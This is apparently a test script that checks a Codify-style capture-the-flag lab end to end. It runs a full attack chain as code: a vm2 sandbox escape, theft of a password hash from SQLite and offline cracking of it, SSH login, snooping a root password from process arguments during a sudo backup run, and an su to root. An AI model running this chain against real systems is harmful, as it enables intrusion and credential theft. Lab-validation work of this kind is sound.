#!/usr/bin/env python3
"""Continuous player-side Codify HTTP -> vm2 -> SSH -> sudo process disclosure -> root."""
from __future__ import annotations

import json
import os
import re
import threading
import time
from pathlib import Path

import attack_chain


ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
FLAGS = json.loads((LAB / "flags/releases/1.0.0.json").read_text(encoding="utf-8"))["flags"]


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    # Begin with the public HTTP playground. No SSH credentials are supplied
    # to the attacker; the foothold must be recovered from the vulnerable app.
    identity = attack_chain.run_editor(attack_chain.upstream_payload("id -un"))
    require(identity.strip() == "svc", "the real vm2 3.9.16 escape did not execute as svc")
    print("PASS: public HTTP playground -> genuine vm2 3.9.16 sandbox escape as svc", flush=True)

    query = "sqlite3 /var/www/contact/tickets.db \"SELECT password FROM users WHERE username='joshua';\""
    hash_value = attack_chain.run_editor(attack_chain.upstream_payload(query)).strip()
    require(hash_value == attack_chain.EXPECTED_HASH, "Contact SQLite did not return the expected Joshua bcrypt hash")
    print("PASS: real Contact SQLite database yielded Joshua's bcrypt hash", flush=True)

    recovered = attack_chain.crack_hash(hash_value)
    require(recovered == attack_chain.JOSHUA_PASSWORD, "offline Hashcat result differs from the recovered password")
    print("PASS: offline Hashcat mode 3200 recovered the SSH credential", flush=True)

    client = attack_chain.connect_ssh(recovered)
    try:
        user_output, user_error, user_status = attack_chain.ssh_command(client, "cat /home/joshua/user.txt")
        require(user_status == 0 and user_output.strip() == FLAGS["user"],
                "SSH joshua did not return the exact User Flag: " + user_error[-500:])
        print("PASS: recovered credential -> SSH joshua -> exact User Flag", flush=True)

        listing, listing_error, listing_status = attack_chain.ssh_command(
            client, "sudo -S -p '' -l", password=recovered
        )
        require(listing_status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "sudo does not authorize the intended backup script: " + listing_error[-500:])
        print("PASS: actual sudo policy authorizes the backup task", flush=True)

        # Observe the real mysql/mysqldump argv from an unprivileged SSH
        # session while the backup task runs. This is the intended disclosure;
        # do not read /root/.creds or the credential release manifest.
        monitor_command = (
            "for i in $(seq 1 3000); do "
            "for p in $(pgrep -x mysql 2>/dev/null; pgrep -x mysqldump 2>/dev/null); do "
            "tr '\\0' ' ' < /proc/$p/cmdline 2>/dev/null; echo; "
            "done; sleep 0.01; done"
        )
        _monitor_stdin, monitor_stdout, _monitor_stderr = client.exec_command(
            monitor_command, timeout=40
        )
        observed: list[bytes] = []

        def collect() -> None:
            observed.extend(monitor_stdout.readlines())

        reader = threading.Thread(target=collect, daemon=True)
        reader.start()
        time.sleep(0.15)

        backup_stdin, backup_stdout, backup_stderr = client.exec_command(
            "sudo -S -p '' /opt/scripts/mysql-backup.sh",
            get_pty=True,
            timeout=90,
        )
        backup_stdin.write(recovered + "\n*\n")
        backup_stdin.flush()
        backup_output = backup_stdout.read().decode("utf-8", "replace")
        backup_error = backup_stderr.read().decode("utf-8", "replace")
        backup_status = backup_stdout.channel.recv_exit_status()
        require(
            backup_status == 0
            and "Password confirmed!" in backup_output
            and "All databases backed up successfully!" in backup_output,
            "the real backup task did not complete: " + backup_output[-1200:] + backup_error[-1200:],
        )
        reader.join(timeout=45)
        try:
            monitor_stdout.channel.close()
        except Exception:
            pass

        arguments = b"\n".join(observed).decode("utf-8", "replace")
        passwords = re.findall(r"(?:^|\s)-p([^\s]+)", arguments)
        passwords = [value for value in passwords if value and value != "''"]
        require(passwords, "could not observe mysql/mysqldump password argument through process inspection")
        recovered_root = passwords[0]
        require(all(value == recovered_root for value in passwords),
                "mysql and mysqldump exposed inconsistent credentials")
        print("PASS: real backup execution exposed the attached -p credential in process arguments", flush=True)

        root_output, root_error, root_status = attack_chain.ssh_command(
            client,
            "printf '%s\\n' '" + recovered_root.replace("'", "'\\''") + "' | su - root -c 'id -u && cat /root/root.txt'",
        )
        lines = root_output.strip().splitlines()
        require(root_status == 0 and lines == ["0", FLAGS["root"]],
                "recovered process argument did not authenticate root or return the exact Root Flag: "
                + root_output[-500:] + root_error[-500:])
        print("PASS: recovered process argument -> local root credential reuse -> exact Root Flag", flush=True)
    finally:
        client.close()

    print("CODIFY_CONTINUOUS_PLAYER_FULL_CHAIN=PASS", flush=True)


if __name__ == "__main__":
    main()
